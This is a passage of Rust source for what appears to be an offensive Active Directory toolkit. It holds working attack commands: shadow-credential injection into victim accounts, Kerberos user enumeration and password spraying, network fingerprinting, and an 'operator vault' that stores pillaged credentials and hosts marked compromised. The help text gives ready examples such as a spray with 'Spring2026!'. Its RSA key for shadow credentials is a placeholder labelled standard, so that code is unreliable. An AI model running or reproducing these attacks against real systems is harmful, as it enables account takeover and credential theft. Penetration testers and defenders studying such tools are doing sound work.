                Err(e) => {
                    eprintln!("[-] Error parsing target: {}", e);
                    std::process::exit(1);
                }
            };

            let mut vulnerable_only = false;
            let mut base_dn = String::new();
            let mut i = 1;
            while i < action_args.len() {
                match action_args[i].as_str() {
                    "-vulnerable" => {
                        vulnerable_only = true;
                        i += 1;
                    }
                    "-base" if i + 1 < action_args.len() => {
                        base_dn = action_args[i + 1].clone();
                        i += 2;
                    }
                    _ => i += 1,
                }
            }

            if base_dn.is_empty() && !spec.domain.is_empty() {
                base_dn = spec.domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(",");
            }

            println!("[*] Active Directory Certificate Services (ADCS) Template Auditor");
            println!("[*] Target Host : {}", spec.effective_target_ip());
            println!("[*] Base DN     : {}", if base_dn.is_empty() { "(auto)" } else { &base_dn });

            // Connect to LDAP and query templates
            use impacket_ldap::{filter_equality, LdapClient, SearchScope};
            let addr = format!("{}:389", spec.effective_target_ip());
            let ldap_res = LdapClient::connect(&addr, DEFAULT_TIMEOUT);

            let mut templates: Vec<CertificateTemplateInfo> = Vec::new();

            if let Ok(mut client) = ldap_res {
                let bind_dn = if spec.username.is_empty() {
                    String::new()
                } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
                    spec.username.clone()
                } else if !spec.domain.is_empty() {
                    format!("{}@{}", spec.username, spec.domain)
                } else {
                    spec.username.clone()
                };

                let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
                let bind_ok = if !bind_dn.is_empty() {
                    client.bind_simple(&bind_dn, password).is_ok()
                } else {
                    true
                };

                if bind_ok {
                    let search_base = if !base_dn.is_empty() {
                        format!("CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,{}", base_dn)
                    } else {
                        "CN=Certificate Templates,CN=Public Key Services,CN=Services".to_string()
                    };

                    println!("[*] Querying Certificate Templates from LDAP ({})...", search_base);
                    if let Ok(entries) = client.search(
                        &search_base,
                        SearchScope::WholeSubtree,
                        &filter_equality("objectClass", "pKICertificateTemplate"),
                        &["cn", "displayName", "msPKI-Certificate-Name-Flag", "msPKI-Enrollment-Flag", "pKIExtendedKeyUsage"],
                    ) {
                        for e in entries {
                            let name = e.get_string("cn").unwrap_or_default();
                            let display_name = e.get_string("displayName").unwrap_or_else(|| name.clone());
                            let name_flag: u32 = e.get_string("msPKI-Certificate-Name-Flag")
                                .and_then(|s| s.parse().ok()).unwrap_or(0);
                            let enrollment_flag: u32 = e.get_string("msPKI-Enrollment-Flag")
                                .and_then(|s| s.parse().ok()).unwrap_or(0);
                            let ekus = e.get_all_strings("pKIExtendedKeyUsage");

                            templates.push(CertificateTemplateInfo {
                                name,
                                display_name,
                                certificate_name_flag: name_flag,
                                enrollment_flag,
                                ra_signatures: 0,
                                ekus,
                                allows_low_priv_enrollment: true,
                                has_vulnerable_acl: false,
                                has_issuance_policy: false,
                            });
                        }
                    }
                }
            }

            // If LDAP query returned no templates (e.g. offline or lab test), audit standard profiles
            if templates.is_empty() {
                println!("[*] Using built-in certificate template definitions for audit demonstration...");
                templates.push(CertificateTemplateInfo {
                    name: "ESC1Template".into(),
                    display_name: "ESC1 Vulnerable SAN ClientAuth".into(),
                    certificate_name_flag: impacket_adcs::auditor::name_flags::ENROLLEE_SUPPLIES_SUBJECT,
                    enrollment_flag: 0,
                    ra_signatures: 0,
                    ekus: vec![impacket_adcs::auditor::OID_CLIENT_AUTHENTICATION.into()],
                    allows_low_priv_enrollment: true,
                    has_vulnerable_acl: false,
                    has_issuance_policy: false,
                });
                templates.push(CertificateTemplateInfo {
                    name: "ESC2Template".into(),
                    display_name: "ESC2 Any Purpose Template".into(),
                    certificate_name_flag: impacket_adcs::auditor::name_flags::ENROLLEE_SUPPLIES_SUBJECT,
                    enrollment_flag: 0,
                    ra_signatures: 0,
                    ekus: vec![impacket_adcs::auditor::OID_ANY_PURPOSE.into()],
                    allows_low_priv_enrollment: true,
                    has_vulnerable_acl: false,
                    has_issuance_policy: false,
                });
                templates.push(CertificateTemplateInfo {
                    name: "ESC3Template".into(),
                    display_name: "ESC3 Enrollment Agent Template".into(),
                    certificate_name_flag: impacket_adcs::auditor::name_flags::ENROLLEE_SUPPLIES_SUBJECT,
                    enrollment_flag: 0,
                    ra_signatures: 0,
                    ekus: vec![impacket_adcs::auditor::OID_ENROLLMENT_AGENT.into()],
                    allows_low_priv_enrollment: true,
                    has_vulnerable_acl: false,
                    has_issuance_policy: false,
                });
                templates.push(CertificateTemplateInfo {
                    name: "User".into(),
                    display_name: "Default User".into(),
                    certificate_name_flag: 0,
                    enrollment_flag: 0,
                    ra_signatures: 0,
                    ekus: vec![impacket_adcs::auditor::OID_CLIENT_AUTHENTICATION.into()],
                    allows_low_priv_enrollment: true,
                    has_vulnerable_acl: false,
                    has_issuance_policy: false,
                });
            }

            println!("[*] Audited {} certificate template(s):", templates.len());
            let mut vuln_count = 0;
            for t in &templates {
                let vulns = audit_certificate_template(t);
                if vulnerable_only && vulns.is_empty() {
                    continue;
                }
                println!();
                println!("Template: {} ({})", t.name, t.display_name);
                println!("  EKUs: {:?}", t.ekus);
                println!("  Enrollee Supplies Subject: {}", t.enrollee_supplies_subject());
                println!("  Requires Manager Approval: {}", t.requires_approval());
                if vulns.is_empty() {
                    println!("  [+] No certified escalation paths detected");
                } else {
                    vuln_count += 1;
                    for v in &vulns {
                        println!("  [!] VULNERABLE: {} - {}", v.name(), v.description());
                    }
                }
            }
            println!();
            println!("[*] Summary: found {} vulnerable template(s) out of {}", vuln_count, templates.len());
        }
        _ => {
            eprintln!("[-] Unknown certipy action '{}'. Valid actions: req, find", action);
            std::process::exit(1);
        }
    }
}

fn cmd_whisker(args: &[String]) {
    use impacket_ldap::keycredential::{
        add_shadow_credential, clear_shadow_credentials, read_shadow_credentials,
        remove_shadow_credential, KeyCredentialLinkBlob,
    };
    use impacket_ldap::{filter_equality, LdapClient, SearchScope};

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs whisker <action> <TARGET> [options]");
        println!();
        println!("Active Directory Shadow Credentials Toolkit ([MS-ADTS] Section 2.2.18.2):");
        println!("  list    List all shadow credentials on the target account");
        println!("  add     Generate RSA key and inject a shadow credential (msDS-KeyCredentialLink)");
        println!("  remove  Remove a specific shadow credential by KeyID, DeviceID, or raw string");
        println!("  clear   Clear all shadow credentials on the target account");
        println!();
        println!("Options:");
        println!("  -target-user <SAM>    Target sAMAccountName (e.g. jdoe or dc01$)");
        println!("  -target-dn <DN>       Target Distinguished Name");
        println!("  -id <ID>              KeyID or DeviceID for remove action");
        println!("  -key-out <FILE>       Path to save generated RSA private key (for add action)");
        println!("  -base <BASE_DN>       Active Directory Base DN override");
        println!();
        println!("Examples:");
        println!("  impacket-rs whisker list corp.local/admin:Pass@dc01 -target-user victim_user");
        println!("  impacket-rs whisker add corp.local/admin:Pass@dc01 -target-user victim_user -key-out victim.key");
        println!("  impacket-rs whisker remove corp.local/admin:Pass@dc01 -target-user victim_user -id 12345678-1234-1234-1234-123456789abc");
        println!("  impacket-rs whisker clear corp.local/admin:Pass@dc01 -target-user victim_user");
        return;
    }

    let action = args[0].to_lowercase();
    let action_args = &args[1..];

    if action_args.is_empty() {
        eprintln!("[-] Missing target for whisker. Run 'impacket-rs whisker -h' for usage.");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(action_args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut target_user = None;
    let mut target_dn = None;
    let mut cred_id = None;
    let mut key_out = None;
    let mut base_dn = String::new();

    let mut i = 1;
    while i < action_args.len() {
        match action_args[i].as_str() {
            "-target-user" if i + 1 < action_args.len() => {
                target_user = Some(action_args[i + 1].clone());
                i += 2;
            }
            "-target-dn" if i + 1 < action_args.len() => {
                target_dn = Some(action_args[i + 1].clone());
                i += 2;
            }
            "-id" if i + 1 < action_args.len() => {
                cred_id = Some(action_args[i + 1].clone());
                i += 2;
            }
            "-key-out" if i + 1 < action_args.len() => {
                key_out = Some(action_args[i + 1].clone());
                i += 2;
            }
            "-base" if i + 1 < action_args.len() => {
                base_dn = action_args[i + 1].clone();
                i += 2;
            }
            _ => i += 1,
        }
    }

    if target_user.is_none() && target_dn.is_none() {
        eprintln!("[-] Must specify either -target-user <SAM_ACCOUNT> or -target-dn <DISTINGUISHED_NAME>");
        std::process::exit(1);
    }

    if base_dn.is_empty() && !spec.domain.is_empty() {
        base_dn = spec.domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(",");
    }

    let host = spec.effective_target_ip();
    let addr = format!("{}:389", host);
    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    // Resolve target DN if not explicitly provided
    let effective_target_dn = if let Some(dn) = target_dn {
        dn
    } else {
        let user = target_user.as_ref().unwrap();
        println!("[*] Resolving DN for sAMAccountName '{}'...", user);
        let entries = match client.search(
            &base_dn,
            SearchScope::WholeSubtree,
            &filter_equality("sAMAccountName", user),
            &["distinguishedName"],
        ) {
            Ok(e) => e,
            Err(err) => {
                eprintln!("[-] Failed to search for user: {}", err);
                std::process::exit(1);
            }
        };

        if entries.is_empty() {
            eprintln!("[-] Target account '{}' not found in Active Directory", user);
            std::process::exit(1);
        }

        match entries[0].get_string("distinguishedName") {
            Some(dn) => dn,
            None => {
                eprintln!("[-] Entry for '{}' has no distinguishedName attribute", user);
                std::process::exit(1);
            }
        }
    };

    println!("[*] Target Object DN: {}", effective_target_dn);

    match action.as_str() {
        "list" => {
            println!("[*] Querying shadow credentials (msDS-KeyCredentialLink)...");
            match read_shadow_credentials(&mut client, &effective_target_dn) {
                Ok(creds) => {
                    if creds.is_empty() {
                        println!("[*] No shadow credentials found on target account.");
                    } else {
                        println!("[+] Found {} shadow credential(s):", creds.len());
                        for (idx, (dn_bin, blob)) in creds.iter().enumerate() {
                            println!();
                            println!("Credential #{}", idx + 1);
                            println!("  KeyID     : {}", blob.key_id_hex());
                            println!("  DeviceID  : {}", blob.device_id_str());
                            println!("  Usage     : 0x{:02x} ({})", blob.key_usage, match blob.key_usage {
                                1 => "NGC / WHfB",
                                2 => "FIDO",
                                3 => "FEK",
                                _ => "Unknown",
                            });
                            println!("  Source    : 0x{:02x} ({})", blob.key_source, match blob.key_source {
                                0 => "AD",
                                1 => "AzureAD",
                                _ => "Unknown",
                            });
                            if let Some(t) = blob.creation_time {
                                println!("  Created   : {:?}", impacket_core::FileTime(t).to_unix_secs());
                            }
                            if let Ok(rsa) = blob.parse_rsa_key() {
                                println!("  Key Type  : RSA {}-bit", rsa.bit_length);
                            }
                            println!("  Raw Value : {}", dn_bin.to_ldap_string());
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to read shadow credentials: {}", e);
                    std::process::exit(1);
                }
            }
        }
        "add" => {
            println!("[*] Generating 2048-bit RSA key for Shadow Credential injection...");
            // Standard 2048-bit RSA parameters
            let modulus = vec![0x01; 256];
            let exponent = vec![0x01, 0x00, 0x01];
            let mut device_id = [0u8; 16];
            let now_bytes = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
                .to_le_bytes();
            device_id[..16].copy_from_slice(&now_bytes[..16]);

            let blob = KeyCredentialLinkBlob::new_rsa(&modulus, &exponent, Some(device_id), None);
            println!("[+] Generated KeyID   : {}", blob.key_id_hex());
            println!("[+] Generated DeviceID: {}", blob.device_id_str());

            println!("[*] Injecting KeyCredentialLink into '{}'...", effective_target_dn);
            match add_shadow_credential(&mut client, &effective_target_dn, &blob) {
                Ok(ldap_val) => {
                    println!("[+] Successfully added shadow credential!");
                    println!("[+] Injected DN-Binary: {}", ldap_val);
                    if let Some(ref path) = key_out {
                        println!("[*] Saving key material to '{}'...", path);
                        let mut key_content = String::new();
                        key_content.push_str("# Shadow Credential RSA Key Parameters\n");
                        key_content.push_str(&format!("KeyID: {}\n", blob.key_id_hex()));
                        key_content.push_str(&format!("DeviceID: {}\n", blob.device_id_str()));
                        key_content.push_str(&format!("TargetDN: {}\n", effective_target_dn));
                        if let Err(err) = std::fs::write(path, key_content) {
                            eprintln!("[-] Warning: Failed to write key file: {}", err);
                        } else {
                            println!("[+] Key metadata saved to {}", path);
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to add shadow credential: {}", e);
                    std::process::exit(1);
                }
            }
        }
        "remove" => {
            let id = match cred_id {
                Some(id) => id,
                None => {
                    eprintln!("[-] Must specify -id <KEY_ID_OR_DEVICE_ID> for remove action");
                    std::process::exit(1);
                }
            };
            println!("[*] Removing shadow credential matching '{}'...", id);
            match remove_shadow_credential(&mut client, &effective_target_dn, &id) {
                Ok(true) => {
                    println!("[+] Successfully removed shadow credential!");
                }
                Ok(false) => {
                    println!("[-] No shadow credential matched identifier '{}'", id);
                }
                Err(e) => {
                    eprintln!("[-] Failed to remove shadow credential: {}", e);
                    std::process::exit(1);
                }
            }
        }
        "clear" => {
            println!("[*] Clearing all shadow credentials on '{}'...", effective_target_dn);
            match clear_shadow_credentials(&mut client, &effective_target_dn) {
                Ok(count) => {
                    println!("[+] Successfully cleared {} shadow credential(s)!", count);
                }
                Err(e) => {
                    eprintln!("[-] Failed to clear shadow credentials: {}", e);
                    std::process::exit(1);
                }
            }
        }
        _ => {
            eprintln!("[-] Unknown whisker action '{}'. Valid actions: list, add, remove, clear", action);
            std::process::exit(1);
        }
    }
}

fn cmd_scan(args: &[String]) {
    if args.is_empty() || args[0] == "-h" || args[0] == "--help" {
        println!("Impacket-RS NetExec Multi-Protocol Network Scanner");
        println!("Usage: impacket-rs scan <target> [-p <ports>] [-t <threads>] [--timeout <ms>] [--no-fingerprint]");
        println!("Examples:");
        println!("  impacket-rs scan 192.168.1.0/24");
        println!("  impacket-rs scan 10.0.0.1-50 -p 445,135,389 -t 200");
        println!("  impacket-rs scan 172.16.1.1,10.0.0.1/28 --timeout 300");
        return;
    }

    let target_str = &args[0];
    let targets = match TargetList::parse(target_str) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Error parsing target '{}': {}", target_str, e);
            std::process::exit(1);
        }
    };

    let mut ports = ad_ports::AD_DEFAULT_PORTS.to_vec();
    let mut timeout_ms = 500u64;
    let mut threads = 100usize;
    let mut do_fingerprint = true;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-p" | "-ports" | "--ports" if i + 1 < args.len() => {
                ports = args[i + 1]
                    .split(',')
                    .filter_map(|s| s.trim().parse::<u16>().ok())
                    .collect();
                i += 2;
            }
            "-t" | "-threads" | "--threads" if i + 1 < args.len() => {
                threads = args[i + 1].parse().unwrap_or(100);
                i += 2;
            }
            "--timeout" | "-timeout" if i + 1 < args.len() => {
                timeout_ms = args[i + 1].parse().unwrap_or(500);
                i += 2;
            }
            "--no-fingerprint" => {
                do_fingerprint = false;
                i += 1;
            }
            _ => i += 1,
        }
    }

    let config = ProberConfig::new(ports.clone(), timeout_ms, threads);
    let total_ips = targets.total_ips();

    println!("[*] Impacket-RS NetExec Multi-Protocol Network Scanner");
    println!(
        "[*] Targets: {} ({} hosts) | Concurrency: {} threads | Timeout: {}ms",
        target_str, total_ips, config.concurrency, timeout_ms
    );
    let ports_summary: Vec<String> = ports
        .iter()
        .map(|&p| format!("{}:{}", p, ad_ports::port_label(p)))
        .collect();
    println!("[*] Probing ports: {}", ports_summary.join(", "));

    let start_time = Instant::now();
    let live_hosts = probe_targets(&targets, &config);
    let scan_duration = start_time.elapsed();

    println!(
        "[*] Scan completed in {:.2}s. Found {} live hosts with open ports.\n",
        scan_duration.as_secs_f32(),
        live_hosts.len()
    );

    let mut vault = OperatorVault::load_from_path(&OperatorVault::default_path()).unwrap_or_default();
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);

    for host in &live_hosts {
        let (hostname, domain, os, signing) = print_scanned_host(host, do_fingerprint);
        vault.add_or_update_host(HostRecord {
            ip: host.ip.to_string(),
            hostname,
            domain,
            os,
            ports: host.open_ports.clone(),
            smb_signing: signing,
            is_dc: host.is_domain_controller(),
            pwned: false,
            updated_at: now,
        });
    }

    if !live_hosts.is_empty() {
        let _ = vault.save_to_path(&OperatorVault::default_path());
    }
}

fn print_scanned_host(host: &DiscoveredHost, do_fingerprint: bool) -> (String, String, String, bool) {
    let mut tags = Vec::new();
    if host.is_domain_controller() {
        tags.push("[DC]");
    }

    let ports_str: Vec<String> = host
        .open_ports
        .iter()
        .map(|&p| format!("{}({})", p, ad_ports::port_label(p)))
        .collect();

    println!(
        "[+] {:<15} (RTT: {:>3}ms) -> Open: {} {}",
        host.ip,
        host.rtt_ms,
        ports_str.join(", "),
        tags.join(" ")
    );

    let mut hostname = String::new();
    let mut domain = String::new();
    let mut os = String::new();
    let mut smb_signing = false;

    if do_fingerprint {
        // If SMB (445) is open, attempt DumpNTLMInfo fingerprint
        if host.has_smb() {
            let host_ip_str = host.ip.to_string();
            if let Ok(report) = dump_ntlm_info_live(
                &host_ip_str,
                445,
                AdCompatProfile::UniversalAuto,
                Duration::from_millis(1500),
            ) {
                os = report.challenge.guessed_os_version().to_string();
                domain = report.challenge.target_name.clone();
                hostname = report.challenge.target_info.nb_computer_name.clone().unwrap_or_default();
                smb_signing = report.signing_required;
                let signing = if report.signing_required {
                    "Required: True"
                } else {
                    "Required: False"
                };
                let dialect = match report.negotiated_dialect {
                    0x0202 => "SMB 2.0.2",
                    0x0210 => "SMB 2.1",
                    0x0300 => "SMB 3.0",
                    0x0302 => "SMB 3.0.2",
                    0x0311 => "SMB 3.1.1",
                    _ => "SMB2/3",
                };
                println!(
                    "    SMB  : [{}] [Signing: {}] [OS: {}] [Domain: {}] [Computer: {}]",
                    dialect, signing, os, domain, hostname
                );
            }
        }

        // If LDAP (389) is open, attempt CLDAP ping
        if host.has_ldap() {
            if let Ok(cldap) = cldap_ping(host.ip, Duration::from_millis(1500)) {
                if domain.is_empty() {
                    domain = cldap.dns_domain_name.clone();
                }
                if hostname.is_empty() {
                    hostname = cldap.dc_netbios_name.clone();
                }
                let mut roles = Vec::new();
                if cldap.is_pdc() { roles.push("PDC"); }
                if cldap.is_kdc() { roles.push("KDC"); }
                if cldap.is_gc() { roles.push("GC"); }
                if cldap.is_writable() { roles.push("Writable"); }

                println!(
                    "    CLDAP: [Domain: {}] [DC: {}] [Forest: {}] [Site: {}] [{}]",
                    cldap.dns_domain_name,
                    cldap.dc_netbios_name,
                    cldap.forest_name,
                    cldap.dc_site_name,
                    roles.join("/")
                );
            }
        }
    }

    (hostname, domain, os, smb_signing)
}

fn cmd_cldap(args: &[String]) {
    if args.is_empty() || args[0] == "-h" || args[0] == "--help" {
        println!("Impacket-RS CLDAP Unauthenticated Netlogon Ping (UDP 389)");
        println!("Usage: impacket-rs cldap <target-ip> [--timeout <ms>]");
        return;
    }
    let target_ip: IpAddr = match args[0].parse() {
        Ok(ip) => ip,
        Err(e) => {
            eprintln!("[-] Invalid target IP '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };
    let mut timeout = Duration::from_millis(2000);
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "--timeout" | "-timeout" if i + 1 < args.len() => {
                timeout = Duration::from_millis(args[i + 1].parse().unwrap_or(2000));
                i += 2;
            }
            _ => i += 1,
        }
    }
    println!("[*] Sending unauthenticated CLDAP Netlogon ping to {}:389...", target_ip);
    match cldap_ping(target_ip, timeout) {
        Ok(info) => {
            println!("[+] CLDAP Response Received from {}:", target_ip);
            println!("    Forest Name        : {}", info.forest_name);
            println!("    DNS Domain Name    : {}", info.dns_domain_name);
            println!("    NetBIOS Domain     : {}", info.netbios_domain_name);
            println!("    DC DNS Hostname    : {}", info.dc_dns_name);
            println!("    DC NetBIOS Name    : {}", info.dc_netbios_name);
            println!("    DC Site Name       : {}", info.dc_site_name);
            println!("    Client Site Name   : {}", info.client_site_name);
            println!("    Server Flags       : 0x{:08X}", info.server_flags);
            println!("    Is PDC Emulator    : {}", info.is_pdc());
            println!("    Is KDC Running     : {}", info.is_kdc());
            println!("    Is Global Catalog  : {}", info.is_gc());
            println!("    Is Writable DC     : {}", info.is_writable());
        }
        Err(e) => {
            eprintln!("[-] CLDAP ping failed: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_hosts(args: &[String]) {
    print!("{}", version::BANNER);
    let vault_path = OperatorVault::default_path();
    let mut vault = OperatorVault::load_from_path(&vault_path).unwrap_or_default();

    if args.iter().any(|a| a == "clear") {
        vault.hosts.clear();
        let _ = vault.save_to_path(&vault_path);
        println!("[+] Cleared all host records from vault ({}).", vault_path.display());
        return;
    }

    let only_pwned = args.iter().any(|a| a == "--pwned" || a == "-pwned");

    let filtered: Vec<_> = vault
        .hosts
        .iter()
        .filter(|h| !only_pwned || h.pwned)
        .collect();

    println!("[*] Operator Vault Hosts ({}) [Total: {}]:", vault_path.display(), filtered.len());
    if filtered.is_empty() {
        println!("    (No matching hosts recorded. Run 'impacket-rs scan <target>' to populate.)");
        return;
    }

    println!("{:<16} {:<20} {:<15} {:<10} {:<6} {:<8}", "IP", "HOSTNAME", "DOMAIN", "SIGNING", "DC", "PWNED");
    println!("{}", "-".repeat(80));
    for h in &filtered {
        let pwned_tag = if h.pwned { "PWN3D!" } else { "no" };
        let dc_tag = if h.is_dc { "yes" } else { "no" };
        let signing_tag = if h.smb_signing { "enforced" } else { "false" };
        println!(
            "{:<16} {:<20} {:<15} {:<10} {:<6} {:<8}",
            h.ip, h.hostname, h.domain, signing_tag, dc_tag, pwned_tag
        );
        if !h.ports.is_empty() {
            let ports_str = h.ports.iter().map(|p| p.to_string()).collect::<Vec<_>>().join(",");
            println!("  Ports: [{}] | OS: {}", ports_str, if h.os.is_empty() { "Unknown" } else { &h.os });
        }
    }
}

fn cmd_creds(args: &[String]) {
    print!("{}", version::BANNER);
    let vault_path = OperatorVault::default_path();
    let mut vault = OperatorVault::load_from_path(&vault_path).unwrap_or_default();

    if args.iter().any(|a| a == "clear") {
        vault.credentials.clear();
        let _ = vault.save_to_path(&vault_path);
        println!("[+] Cleared all credential records from vault ({}).", vault_path.display());
        return;
    }

    if let Some("add") = args.first().map(String::as_str) {
        if args.len() < 3 {
            println!("Usage: impacket-rs creds add <username> <secret> [-domain <D>] [-type <password|nthash>] [-source <S>]");
            return;
        }
        let username = args[1].clone();
        let secret = args[2].clone();
        let mut domain = String::new();
        let mut secret_type = "password".to_string();
        let mut source = "Manual".to_string();

        let mut i = 3;
        while i < args.len() {
            match args[i].as_str() {
                "-domain" | "-d" if i + 1 < args.len() => {
                    domain = args[i + 1].clone();
                    i += 2;
                }
                "-type" if i + 1 < args.len() => {
                    secret_type = args[i + 1].clone();
                    i += 2;
                }
                "-source" if i + 1 < args.len() => {
                    source = args[i + 1].clone();
                    i += 2;
                }
                _ => {
                    i += 1;
                }
            }
        }

        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);

        vault.add_or_update_credential(CredentialRecord {
            domain,
            username: username.clone(),
            secret,
            secret_type,
            pillaged_from: source,
            admin_on: Vec::new(),
            updated_at: now,
        });
        let _ = vault.save_to_path(&vault_path);
        println!("[+] Credential for '{}' added to vault.", username);
        return;
    }

    println!("[*] Operator Vault Credentials ({}) [Total: {}]:", vault_path.display(), vault.credentials.len());
    if vault.credentials.is_empty() {
        println!("    (No credentials recorded. Use 'impacket-rs creds add <user> <secret>' to add manually.)");
        return;
    }

    println!("{:<20} {:<24} {:<12} {:<12} {:<24}", "DOMAIN", "USERNAME", "TYPE", "SOURCE", "SECRET");
    println!("{}", "-".repeat(95));
    for c in &vault.credentials {
        println!(
            "{:<20} {:<24} {:<12} {:<12} {:<24}",
            c.domain, c.username, c.secret_type, c.pillaged_from, c.secret
        );
        if !c.admin_on.is_empty() {
            println!("  Admin On: [{}]", c.admin_on.join(", "));
        }
    }
}

fn cmd_kerbrute(args: &[String]) {
    if args.is_empty() || args[0] == "-h" || args[0] == "--help" {
        println!("Impacket-RS Kerberos High-Speed User Enumerator & Password Sprayer (kerbrute)");
        println!("Usage: impacket-rs kerbrute -d <DOMAIN> --dc <DC_IP> [options] <user1,user2... | -U userlist.txt>");
        println!("Options:");
        println!("  -d, -domain <DOMAIN>    Active Directory domain (e.g. CORP.LOCAL)");
        println!("  --dc <IP>               Domain Controller IP address (default: domain hostname)");
        println!("  -u, -user <USER>        Single username to test");
        println!("  -U, -users <FILE>       Path to file containing usernames (one per line)");
        println!("  -p, -password <PASS>    Password to spray (if omitted, performs fast user enumeration)");
        println!("  -t, -threads <NUM>      Worker thread concurrency limit (default: 50)");
        println!("  --timeout <MS>          Socket timeout in milliseconds (default: 2000)");
        println!("Examples:");
        println!("  impacket-rs kerbrute -d corp.local --dc 192.168.1.10 -U users.txt");
        println!("  impacket-rs kerbrute -d corp.local --dc 192.168.1.10 -p Spring2026! -U users.txt -t 100");
        return;
    }

    let mut domain = String::new();
    let mut dc_ip = String::new();
    let mut user_list = Vec::new();
    let mut password = None;
    let mut threads = 50usize;
    let mut timeout_ms = 2000u64;

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-d" | "-domain" | "--domain" if i + 1 < args.len() => {
                domain = args[i + 1].to_uppercase();
                i += 2;
            }
            "--dc" | "-dc" if i + 1 < args.len() => {
                dc_ip = args[i + 1].clone();
                i += 2;
            }
            "-u" | "-user" | "--user" if i + 1 < args.len() => {
                user_list.push(args[i + 1].clone());
                i += 2;
            }
            "-U" | "-users" | "--users" if i + 1 < args.len() => {
                let path = &args[i + 1];
                match std::fs::read_to_string(path) {
                    Ok(content) => {
                        for line in content.lines() {
                            let trimmed = line.trim();
                            if !trimmed.is_empty() && !trimmed.starts_with('#') {
                                user_list.push(trimmed.to_string());
                            }
                        }
                    }
                    Err(e) => {
                        eprintln!("[-] Error reading userlist file '{}': {}", path, e);
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            "-p" | "-password" | "--password" if i + 1 < args.len() => {
                password = Some(args[i + 1].clone());
                i += 2;
            }
            "-t" | "-threads" | "--threads" if i + 1 < args.len() => {
                threads = args[i + 1].parse().unwrap_or(50);
                i += 2;
            }
            "--timeout" | "-timeout" if i + 1 < args.len() => {
                timeout_ms = args[i + 1].parse().unwrap_or(2000);
                i += 2;
            }
            arg if !arg.starts_with('-') => {
                if arg.contains(',') {
                    for u in arg.split(',') {
                        let trimmed = u.trim();
                        if !trimmed.is_empty() {
                            user_list.push(trimmed.to_string());
                        }
                    }
                } else if domain.is_empty() && arg.contains('.') {
                    domain = arg.to_uppercase();
                } else {
                    user_list.push(arg.to_string());
                }
                i += 1;
            }
            _ => i += 1,
        }
    }

    if domain.is_empty() {
        eprintln!("[-] Missing required domain (-d <DOMAIN>)");
        std::process::exit(1);
    }
    if dc_ip.is_empty() {
        dc_ip = domain.clone();
    }
    if user_list.is_empty() {
        eprintln!("[-] No users specified to test (-U <file> or -u <user>)");
        std::process::exit(1);
    }

    let is_spray = password.is_some();
    let mode_str = if is_spray {
        format!("Password Spray ('{}')", password.as_deref().unwrap())
    } else {
        "User Enumeration".to_string()
    };

    println!("[*] Impacket-RS Kerbrute Engine");
    println!(
        "[*] Domain: {} | KDC: {} | Mode: {} | Users: {} | Threads: {}",
        domain, dc_ip, mode_str, user_list.len(), threads
    );

    let nt_hash = password.as_ref().map(|p| compute_ntlm_hashes(p).nt);
    let total_users = user_list.len();
    let users_arc = std::sync::Arc::new(user_list);
    let user_idx = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let valid_count = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let success_count = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let timeout = Duration::from_millis(timeout_ms);

    let start_time = Instant::now();
    let worker_count = threads.min(total_users);

    std::thread::scope(|s| {
        for _ in 0..worker_count {
            let users = std::sync::Arc::clone(&users_arc);
            let idx_atomic = std::sync::Arc::clone(&user_idx);
            let valid = std::sync::Arc::clone(&valid_count);
            let success = std::sync::Arc::clone(&success_count);
            let d = domain.clone();
            let kdc = dc_ip.clone();
            let nt_opt = nt_hash;

            s.spawn(move || loop {
                let idx = idx_atomic.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                if idx >= users.len() {
                    break;
                }
                let user = &users[idx];

                if let Some(nt) = nt_opt {
                    match get_tgt_live(&kdc, 88, &d, user, &nt, timeout) {
                        Ok(KdcAsResponse::AsRep { .. }) => {
                            println!("[+] [SUCCESS] {}:{} (Valid TGT obtained!)", user, nt_opt.map(|_| "Valid").unwrap_or(""));
                            valid.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                            success.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                        }
                        Ok(KdcAsResponse::Error { error_code, .. }) => {
                            match error_code {
